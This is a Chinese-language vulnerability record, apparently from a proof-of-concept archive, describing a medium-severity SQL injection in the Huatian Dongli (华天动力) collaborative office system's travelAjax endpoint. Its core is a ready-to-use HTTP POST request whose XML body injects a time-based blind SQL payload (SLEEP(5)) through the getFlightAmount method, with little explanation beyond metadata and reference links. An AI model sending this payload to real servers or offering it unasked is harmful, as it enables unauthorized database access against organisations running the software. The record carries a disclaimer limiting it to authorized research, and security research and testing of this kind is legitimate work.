---
title: 华天动力协同办公系统travelAjax存在SQL注入漏洞
cve: ''
severity: 中危
type: SQL注入
vendor: 华天动力
product: 华天动力协同办公系统travel Ajax
published: '2025-11-28'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10399.html
biupoc_url: https://poc.biu.life/ti/WFspnlytCgb3uSJVLTPA9kgCfXEkZI92775JkNa-UncLhMd2gql5iIp9xyPaO6M6Yr-OG6CqacAhaDUBf4VhLcs9pdzVfITPEH9S8e8WSmnLSj1LCkbtuA
references:
- https://cn-sec.com/archives/4730110.html
- https://www.gm7.org/archives/19504
- https://www.ddpoc.com/DVB-2025-10399.html
- https://security.zone.ci/e/tags/?tagname=%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B
- https://cn-sec.com/archives/tag/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B
- http://wiki.tidesec.com/log
- https://zhuanlan.zhihu.com/p/1990942848875528611
---

# 华天动力协同办公系统travelAjax存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WFspnlytCgb3uSJVLTPA9kgCfXEkZI92775JkNa-UncLhMd2gql5iIp9xyPaO6M6Yr-OG6CqacAhaDUBf4VhLcs9pdzVfITPEH9S8e8WSmnLSj1LCkbtuA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：华天动力协同办公系统travel Ajax
- **收录日期**：2025-11-28
- **PoC 状态**：Public

## 描述

华天动力协同办公系统travelAjax存在SQL注入漏洞

## PoC

```http
POST /OAapp/bfapp/buffalo/travelAjax HTTP/1.1
Content-Type: text/xml;charset=UTF-8

<buffalo-call>
<method>getFlightAmount</method>
<string>-1' AND (SELECT 8445 FROM (SELECT(SLEEP(5)))VlEC) AND 'iUle'='iUle</string>
</buffalo-call>
```

独立文件：[`pocs/2025/2025_华天动力协同办公系统travelajax存在sql注入漏洞.http`](../../pocs/2025/2025_华天动力协同办公系统travelajax存在sql注入漏洞.http)


## 参考链接

- https://cn-sec.com/archives/4730110.html
- https://www.gm7.org/archives/19504
- https://www.ddpoc.com/DVB-2025-10399.html
- https://security.zone.ci/e/tags/?tagname=%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B
- https://cn-sec.com/archives/tag/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B
- http://wiki.tidesec.com/log
- https://zhuanlan.zhihu.com/p/1990942848875528611
